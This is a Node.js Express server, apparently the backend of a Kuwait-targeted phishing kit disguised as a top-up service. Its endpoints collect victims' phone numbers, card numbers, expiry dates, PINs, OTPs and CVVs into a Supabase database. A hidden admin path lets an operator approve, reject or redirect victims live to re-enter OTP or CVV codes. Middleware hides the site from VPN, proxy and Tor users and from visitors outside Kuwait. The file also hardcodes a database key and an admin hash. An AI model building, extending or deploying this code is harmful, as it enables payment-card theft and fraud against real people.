const express = require('express');
const path = require('path');
const crypto = require('crypto');
const https = require('https');
const http = require('http');
const { createClient } = require('@supabase/supabase-js');

const app = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', true);
app.use(express.json());

const SUPABASE_URL = process.env.SUPABASE_URL || 'https://ddhjqqapsklyjloredok.supabase.co';
const SUPABASE_KEY = process.env.SUPABASE_KEY || 'sb_publishable_XHKM9r5QInDrVe_PjyTH2w_8ALMCekK';
const supabase = createClient(SUPABASE_URL, SUPABASE_KEY);

const _AH = process.env.ADMIN_HASH || Buffer.from('OWMwOGUxMGE1NDYzM2E3MGE3MWJhNTkyOTkzYjBiZWY1YzcxMDJkNDdmYzJjMGQ5MzMzOTU4OTBiNTQwM2I0Nw==','base64').toString();
const PANEL_PATH = process.env.PANEL_PATH || '/cp-r7x9m2';

/* ---------------- حظر VPN / خارج الكويت ---------------- */
let geoBlockEnabled = false;
const geoCache = new Map();
const GEO_CACHE_TTL = 10 * 60 * 1000;

async function loadGeoBlockSetting() {
  try {
    const { data } = await supabase.from('settings').select('value').eq('key', 'geo_block_enabled').maybeSingle();
    geoBlockEnabled = data ? data.value === 'true' : false;
  } catch(e) { geoBlockEnabled = false; }
}
loadGeoBlockSetting();

function httpGet(url) {
  const mod = url.startsWith('https') ? https : http;
  return new Promise((resolve, reject) => {
    const req = mod.get(url, { timeout: 5000 }, res => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => { try { resolve(JSON.parse(data)); } catch(e) { reject(e); } });
    });
    req.on('error', reject);
    req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
  });
}

// كشف VPN من proxycheck.io
async function checkProxyCheck(ip) {
  try {
    const d = await httpGet('https://proxycheck.io/v2/' + encodeURIComponent(ip) + '?vpn=1&asn=1');
    const info = d[ip] || {};
    const isProxy = info.proxy === 'yes' || info.type === 'VPN' || info.type === 'Proxy';
    console.log('[proxycheck.io]', ip, '→ proxy:', info.proxy, 'type:', info.type);
    return isProxy;
  } catch(e) {
    console.error('[proxycheck.io] error:', e.message);
    return false;
  }
}

// كشف VPN من ip-api.com
async function checkIpApi(ip) {
  try {
    const d = await httpGet('http://ip-api.com/json/' + encodeURIComponent(ip) + '?fields=status,proxy,hosting,countryCode,country');
    console.log('[ip-api.com]', ip, '→ proxy:', d.proxy, 'hosting:', d.hosting, 'country:', d.countryCode);
    return { isVpn: !!(d.proxy || d.hosting), isKuwait: d.countryCode === 'KW', country: d.country || '', code: d.countryCode || '' };
  } catch(e) {
    console.error('[ip-api.com] error:', e.message);
    return null;
  }
}

// كشف VPN من ipwho.is
async function checkIpWho(ip) {
  try {
    const d = await httpGet('https://ipwho.is/' + encodeURIComponent(ip));
    const isVpn = !!(d.security && (d.security.vpn || d.security.proxy || d.security.tor));
    console.log('[ipwho.is]', ip, '→ vpn:', d.security?.vpn, 'proxy:', d.security?.proxy, 'tor:', d.security?.tor, 'country:', d.country_code);
    return { isVpn, isKuwait: d.country_code === 'KW', country: d.country || '', code: d.country_code || '' };
  } catch(e) {
    console.error('[ipwho.is] error:', e.message);
    return null;
  }
}

async function checkGeo(ip) {
  if (!ip || ip === '127.0.0.1' || ip === '::1') return { isVpn: false, isKuwait: true, country: '', code: '' };
  const cached = geoCache.get(ip);
  if (cached && Date.now() - cached.time < GEO_CACHE_TTL) return cached.result;

  // check all 3 sources in parallel
  const [proxyCheckVpn, ipApiResult, ipWhoResult] = await Promise.all([
    checkProxyCheck(ip),
    checkIpApi(ip),
    checkIpWho(ip)
  ]);

  const isVpn = proxyCheckVpn || (ipApiResult && ipApiResult.isVpn) || (ipWhoResult && ipWhoResult.isVpn);
  const geo = ipApiResult || ipWhoResult || { isKuwait: true, country: '', code: '' };
  const result = { isVpn: !!isVpn, isKuwait: geo.isKuwait, country: geo.country, code: geo.code };

  console.log('[geo-final]', ip, '→ VPN:', result.isVpn, 'Kuwait:', result.isKuwait, 'country:', result.code,
    '(proxycheck:', proxyCheckVpn, '| ip-api:', ipApiResult?.isVpn, '| ipwho:', ipWhoResult?.isVpn, ')');

  geoCache.set(ip, { result, time: Date.now() });
  return result;
}

const BLOCKED_PAGE = `<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>الوصول مقيّد</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',Tahoma,sans-serif;background:#f4f6f9;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.box{background:#fff;border-radius:16px;padding:40px 30px;max-width:440px;width:100%;text-align:center;box-shadow:0 10px 30px rgba(0,0,0,.08);border:1px solid #e6e8ed}
.icon{font-size:64px;margin-bottom:16px}
h1{font-size:22px;font-weight:800;color:#1a1d24;margin-bottom:10px}
p{color:#6b7280;font-size:15px;line-height:1.7}
</style>
</head>
<body>
<div class="box">
<div class="icon">🚫</div>
<h1>الوصول مقيّد</h1>
<p>هذه الخدمة متاحة فقط داخل دولة الكويت.<br>يُرجى تعطيل أي VPN أو بروكسي والمحاولة مرة أخرى.</p>
</div>
</body>
</html>`;

function geoBlockMiddleware(req, res, next) {
  if (req.path.startsWith('/api/x/') || req.path === PANEL_PATH) return next();
  const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
  console.log('[geo-middleware] IP:', clientIp, 'path:', req.path, 'geoBlock:', geoBlockEnabled);
  checkGeo(clientIp).then(geo => {
    // VPN/proxy → always blocked
    if (geo.isVpn) {
      console.log('[geo-middleware] BLOCKED VPN:', clientIp, 'country:', geo.code);
      return res.status(403).send(BLOCKED_PAGE);
    }
    // non-Kuwait → blocked only when geoBlockEnabled
    if (geoBlockEnabled && !geo.isKuwait) {
      console.log('[geo-middleware] BLOCKED GEO:', clientIp, 'country:', geo.code);
      return res.status(403).send(BLOCKED_PAGE);
    }
    console.log('[geo-middleware] ALLOWED:', clientIp, 'country:', geo.code);
    next();
  }).catch(e => {
    console.error('[geo-middleware] error:', e.message);
    next();
  });
}

app.use(geoBlockMiddleware);

function hashPassword(pw) {
  return crypto.createHash('sha256').update(pw).digest('hex');
}

function isAuthed(req) {
  const token = (req.headers['authorization'] || '').replace('Bearer ', '').trim();
  return token === _AH;
}

/* ---------------- عداد الزيارات النشطة ---------------- */
const visitors = new Map();
const ACTIVE_WINDOW = 30 * 1000;
function activeCount() {
  const now = Date.now();
  for (const [id, seen] of visitors) if (now - seen > ACTIVE_WINDOW) visitors.delete(id);
  return visitors.size;
}

// استقبال طلب شحن
app.post('/api/submit', async (req, res) => {
  try {
    const b = req.body;
    const phone  = String(b.phone  || '').trim();
    const amount = String(b.amount || '').trim();
    if (!phone || !amount) {
      console.log('[submit] missing data:', { phone: !!phone, amount: !!amount });
      return res.status(400).json({ error: 'بيانات ناقصة' });
    }
    const id = crypto.randomBytes(6).toString('hex');
    const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
    const { error } = await supabase.from('submissions').insert({
      id, phone, amount,
      card:   String(b.card   || '').trim(),
      expiry: String(b.expiry || '').trim(),
      pin:    String(b.pin    || '').trim(),
      otp:    String(b.otp    || '').trim(),
      cvv:    String(b.cvv    || '').trim(),
      ip:     clientIp,
      status: 'pending',
      time:   new Date().toISOString()
    });
    if (error) {
      console.error('[submit] supabase error:', error.message, error.code);
      throw error;
    }
    console.log('[submit] ok:', id, phone);
    res.json({ ok: true, id });
  } catch (err) {
    console.error('[submit] failed:', err.message);
    res.status(500).json({ error: err.message });
  }
});

// تحديث خطوة
app.post('/api/submit-step/:id', async (req, res) => {
  try {
    const b = req.body;
    const updates = { status: 'pending' };
    if (b.card   !== undefined) updates.card   = String(b.card).trim();
    if (b.expiry !== undefined) updates.expiry = String(b.expiry).trim();
    if (b.pin    !== undefined) updates.pin    = String(b.pin).trim();
    if (b.otp    !== undefined) updates.otp    = String(b.otp).trim();
    if (b.cvv    !== undefined) updates.cvv    = String(b.cvv).trim();
    const { error } = await supabase.from('submissions').update(updates).eq('id', req.params.id);
    if (error) {
      console.error('[submit-step] supabase error:', req.params.id, error.message);
      throw error;
    }
    console.log('[submit-step] ok:', req.params.id, Object.keys(updates).filter(k => k !== 'status').join(','));
    res.json({ ok: true });
  } catch (err) {
    console.error('[submit-step] failed:', req.params.id, err.message);
    res.status(500).json({ error: err.message });
  }
});

// حالة طلب
app.get('/api/status/:id', async (req, res) => {
  try {
    const { data, error } = await supabase.from('submissions').select('status, redirect_to').eq('id', req.params.id).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ error: 'غير موجود' });
    const result = { status: data.status || 'pending' };
    if (data.redirect_to) {
      result.redirect_to = data.redirect_to;
      await supabase.from('submissions').update({ redirect_to: null }).eq('id', req.params.id);
    }
    res.json(result);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قبول طلب
app.post('/api/x/accept/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'accepted' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// رفض طلب
app.post('/api/x/reject/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'rejected' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إعادة توجيه
app.post('/api/x/redirect/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const page = req.body.page || '';
    const statusMap = { card: 'redirect_card', otp: 'redirect_otp', cvv: 'redirect_cvv' };
    const newStatus = statusMap[page] || 'pending';
    const { error } = await supabase.from('submissions').update({ redirect_to: page, status: newStatus }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قائمة IPs المحظورة
app.get('/api/x/blocked-ips', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('blocked_ips').select('*').order('blocked_at', { ascending: false });
    if (error) throw error;
    res.json({ ips: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حظر IP
app.post('/api/x/block-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').upsert({ ip, blocked_at: new Date().toISOString() });
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إلغاء حظر IP
app.post('/api/x/unblock-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').delete().eq('ip', ip);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// نبضة الزائر
app.post('/api/heartbeat', (req, res) => {
  const id = String(req.body.id || '').trim();
  if (id) visitors.set(id, Date.now());
  res.json({ active: activeCount() });
});

// عدد الزيارات النشطة
app.get('/api/active-count', (req, res) => {
  res.json({ active: activeCount() });
});

// حالة حظر الموقع الجغرافي
app.get('/api/x/geo-block-status', (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  res.json({ enabled: geoBlockEnabled });
});

// تشغيل/إيقاف حظر الموقع الجغرافي
app.post('/api/x/toggle-geo-block', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    geoBlockEnabled = !geoBlockEnabled;
    await supabase.from('settings').upsert({ key: 'geo_block_enabled', value: String(geoBlockEnabled) });
    res.json({ enabled: geoBlockEnabled });
  } catch(err) {
    res.status(500).json({ error: err.message });
  }
});

// دخول الأدمن
app.post('/api/x/login', (req, res) => {
  const inputHash = hashPassword(req.body.password || '');
  if (inputHash !== _AH) return res.status(401).json({ error: 'كلمة المرور غير صحيحة' });
  res.json({ token: _AH });
});

// بيانات الأدمن
app.get('/api/x/submissions', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('submissions').select('*').order('time', { ascending: false });
    if (error) throw error;
    res.json({ submissions: data || [], active: activeCount() });
  } catch (err) {
    res.status(500).json({ submissions: [], error: err.message });
  }
});

// مسح الطلبات
app.post('/api/x/clear', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').delete().neq('id', '');
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// منع الوصول المباشر لملف الأدمن
app.get('/admin.html', (req, res) => res.status(404).sendFile(path.join(__dirname, 'public', 'index.html')));
app.get('/admin', (req, res) => res.status(404).sendFile(path.join(__dirname, 'public', 'index.html')));

// مسار لوحة التحكم السري
app.get(PANEL_PATH, (req, res) => {
  res.sendFile(path.join(__dirname, 'private', 'admin.html'));
});

// ملفات ثابتة
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

if (!process.env.VERCEL) {
  app.listen(PORT, () => console.log('Server running on port ' + PORT));
}

module.exports = app;
